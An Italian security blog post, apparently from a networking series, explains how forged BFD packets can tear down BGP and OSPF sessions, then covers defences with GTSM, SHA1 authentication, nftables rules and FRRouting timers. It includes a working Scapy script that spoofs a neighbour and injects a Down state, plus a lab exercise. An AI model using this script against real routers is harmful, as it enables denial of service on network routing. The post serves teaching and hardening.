---
title: "BFD sotto attacco: far cadere i vicini BGP e OSPF con un pacchetto"
description: "BFD rileva i guasti di link in decine di millisecondi, ma un pacchetto UDP forgiato basta ad abbattere la sessione e con lei BGP e OSPF. Come funziona, come si attacca e come si difende con GTSM e autenticazione."
slug: "bfd-security-authentication"
date: 2026-12-23T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Attacks
    - Hardening
keywords:
    - BFD
    - Bidirectional Forwarding Detection
    - GTSM
    - BGP
    - OSPF
    - denial of service
image: "cover.png"
toc: true
math: true
links:
  - title: "RFC 5880 — Bidirectional Forwarding Detection (BFD)"
    description: "La specifica di base di BFD: macchina a stati, timer, discriminator e meccanismi di autenticazione."
    website: https://www.rfc-editor.org/rfc/rfc5880
  - title: "RFC 5881 — BFD for IPv4 and IPv6 (Single Hop)"
    description: Il trasporto di BFD su UDP porta 3784 con TTL 255 per i collegamenti diretti.
    website: https://www.rfc-editor.org/rfc/rfc5881
  - title: "RFC 5883 — BFD for Multihop Paths"
    description: BFD su UDP porta 4784 per percorsi multi-hop, dove il controllo sul TTL non basta più.
    website: https://www.rfc-editor.org/rfc/rfc5883
  - title: "RFC 5082 — The Generalized TTL Security Mechanism (GTSM)"
    description: Il principio di accettare solo pacchetti con TTL 255 per garantire che il mittente sia a un hop.
    website: https://www.rfc-editor.org/rfc/rfc5082
---

## Perché conta

BGP e OSPF scoprono un guasto con i loro timer: l'hold time di BGP è di norma 90 secondi, il dead
interval di OSPF 40. Troppo, se sopra c'è traffico voce o finanziario. **BFD** (RFC 5880) nasce per
questo: un protocollo di keepalive leggerissimo, indipendente dal routing, che scambia pacchetti ogni
poche decine di millisecondi e dichiara il link morto in meno di un secondo. Quando BFD cade, avvisa
BGP, OSPF o IS-IS, che chiudono subito l'adiacenza e convergono sul percorso alternativo.

Questo accoppiamento è anche il rischio. Se la sessione BFD è l'interruttore che spegne il routing, chi
riesce a farla cadere abbatte BGP e OSPF con un solo pacchetto, senza dover toccare nemmeno un
messaggio del protocollo di routing. È la stessa famiglia di problemi del
[TCP reset injection]({{< relref "post/tcp-reset-injection-rfc5961" >}}), ma con un bersaglio più
sensibile: il piano di controllo dell'intera rete.

## Come funziona

Due router stabiliscono una sessione BFD con un three-way handshake sugli stati
`Down → Init → Up`. Ognuno sceglie un **My Discriminator** a 32 bit e, quando conosce quello
dell'altro, lo inserisce come **Your Discriminator**. Dopo, i pacchetti di controllo viaggiano su
UDP/3784 con TTL 255 (single hop, RFC 5881). Il tempo di rilevamento è

$$T_{detect} = \text{DetectMult} \cdot \max(\text{RequiredMinRxInterval}_{locale},\ \text{DesiredMinTxInterval}_{remoto})$$

Con intervalli di 50 ms e `DetectMult = 3`, il guasto è dichiarato dopo 150 ms. Il rovescio della
medaglia: a questa velocità basta *perdere* tre pacchetti per far cadere la sessione, e bastano pochi
millisecondi di congestione o di CPU saturata sul control plane per scatenare un flap.

```mermaid
stateDiagram-v2
    [*] --> Down
    Down --> Init: ricevuto pacchetto, remoto Down
    Init --> Up: remoto Init o Up
    Up --> Down: T_detect scaduto
    Up --> Down: pacchetto con stato AdminDown/Down
    Init --> Down: T_detect scaduto
```

La transizione `Up → Down` scatta anche se arriva un pacchetto che dichiara lo stato `Down`: è la
leva dell'attacco.

## L'attacco

BFD senza autenticazione accetta qualunque pacchetto con i discriminator giusti. Su un link diretto
questi valori si leggono in chiaro con `tcpdump`; su un percorso più lungo il My Discriminator è un
numero a 32 bit, ma i router spesso li assegnano in sequenza e quindi sono prevedibili. Il pacchetto
forgiato dichiara lo stato `Down` con la sorgente del vicino:

```python
from scapy.all import IP, UDP, Raw, send
import struct

SRC, DST = "192.0.2.1", "192.0.2.2"      # vicino legittimo -> vittima
MY_DISC, YOUR_DISC = 0x1A2B3C4D, 0x11223344   # letti con tcpdump -i eth0 udp port 3784

vers_diag = (1 << 5) | 0                 # versione 1, diagnostic 0
state_flags = (1 << 6)                   # stato Down (1), nessun flag
pkt = struct.pack("!BBBBIIIII", vers_diag, state_flags, 3, 24,
                  MY_DISC, YOUR_DISC, 50000, 50000, 0)

# TTL 255 e' obbligatorio per essere accettato: funziona solo se l'attaccante e' sul link
send(IP(src=SRC, dst=DST, ttl=255) / UDP(sport=49152, dport=3784) / Raw(pkt))
```

Il TTL a 255 vale solo per un attaccante *sullo stesso segmento* (o dietro un tunnel
non filtrato, vedi [GRE/IP-in-IP]({{< relref "post/gre-ipip-tunnel-security" >}})). Da remoto il
pacchetto arriva con TTL inferiore e il GTSM lo scarta: ma BFD multihop (UDP/4784, RFC 5883) non può
applicare il controllo, e lì il solo ostacolo è l'indovinare i discriminator. Il risultato è lo stesso
di un reset: sessione giù, adiacenza BGP chiusa, route ritirate, convergenza forzata. Se ripetuto ogni
secondo, tiene la rete in flapping permanente.

## La difesa

Tre livelli, dal più economico. Primo, **GTSM** (RFC 5082): accettare BFD single hop solo con
TTL 255 e solo dai vicini noti, e bloccare UDP/3784 e 4784 dagli altri. Secondo, autenticazione
**keyed SHA1** o **meticulous keyed SHA1** (RFC 5880 §6.7): ogni pacchetto porta un digest che
include una chiave condivisa e un numero di sequenza, quindi l'iniezione e il replay falliscono.
Terzo, **dampening** del flapping, così un attacco residuo non trasforma ogni caduta in una
riconvergenza completa.

```nft {hl_lines=[4,5,6]}
table inet bfd_guard {
    chain input {
        type filter hook input priority 0;
        udp dport 3784 ip ttl != 255 drop
        udp dport 3784 ip saddr != { 192.0.2.1, 192.0.2.5 } drop
        udp dport 4784 ip saddr != { 198.51.100.7 } drop
    }
}
```

Le righe evidenziate scartano BFD single hop con TTL diverso da 255 o da sorgenti non attese, e
restringono il multihop al solo peer previsto. Con FRRouting si agisce sui timer:

```conf {hl_lines=[4,5]}
bfd
 peer 192.0.2.1 interface eth1
  detect-multiplier 3
  receive-interval 300
  transmit-interval 300
  no shutdown
 !
!
router bgp 65001
 neighbor 192.0.2.1 remote-as 65002
 neighbor 192.0.2.1 bfd
```

Gli intervalli a 300 ms (evidenziati) sono una scelta difensiva: con 50 ms bastano pochi millisecondi
di jitter per un falso positivo, e intervalli più larghi riducono la finestra in cui una raffica
forgiata trova la sessione a rischio. FRRouting non implementa l'autenticazione BFD nelle versioni
più comuni: dove serve, si ricorre a piattaforme che la supportano (keyed SHA1 su molti router
carrier-class) oppure si protegge il link a livello 2 con
[MACsec]({{< relref "post/macsec-layer2-encryption" >}}). Sulla fiducia ai vicini vale quanto detto
in [control plane policing]({{< relref "post/control-plane-policing" >}}): limitare il rate verso la
CPU, così un flood di pacchetti BFD non affama la sessione legittima.

## Lab

Con due router FRRouting in due namespace collegati da una veth e un terzo namespace come intruso:

1. Stabilisci una sessione BGP con BFD e verifica con `vtysh -c "show bfd peers"` lo stato `up`.
2. Dal terzo nodo, sullo stesso segmento, invia il pacchetto dello script con i discriminator
   letti da `tcpdump`. Cosa succede alla sessione BGP?
3. Applica la regola nftables e ripeti. Cosa cambia se l'attaccante sta due hop più in là?

{{< rawhtml >}}
<details><summary>Soluzione</summary>
<ol>
<li><code>show bfd peers</code> mostra <code>Status: up</code> con i discriminator locale e remoto;
sono gli stessi valori che <code>tcpdump -i eth1 udp port 3784</code> rivela in chiaro.</li>
<li>La sessione BFD passa a <code>down</code> alla ricezione del pacchetto con stato Down, e FRR
chiude subito l'adiacenza BGP: <code>show bgp summary</code> mostra il vicino in <code>Idle</code>
senza che sia scaduto alcun hold time.</li>
<li>Sullo stesso segmento non cambia nulla: lo script usa come sorgente l'IP del vicino e TTL 255, quindi
il pacchetto supera entrambi i filtri. Lì servono l'autenticazione BFD o MACsec. Se l'attaccante sta due hop più in là il TTL arriva a 253 o meno e <code>ip ttl != 255</code> lo
scarta comunque: il controllo GTSM rende irraggiungibile il single hop da remoto.</li>
</ol>
</details>
{{< /rawhtml >}}

## Conclusione

BFD è un ottimo esempio di protocollo il cui valore (rapidità) è anche la sua superficie d'attacco:
un solo pacchetto credibile sposta un'intera rete in riconvergenza. Le difese sono economiche: GTSM e
filtri per sorgente come base, autenticazione keyed SHA1 dove la piattaforma la supporta, timer non
estremi e dampening per evitare che un falso positivo diventi un'interruzione. Come per
[OSPF]({{< relref "post/ospf-security-authentication" >}}) e
[BGP]({{< relref "post/bgp-security-rpki" >}}), il principio è non fidarsi del segmento.

**Prossimo nella serie:** [Torna alla roadmap]({{< relref "post/network-security-roadmap" >}})
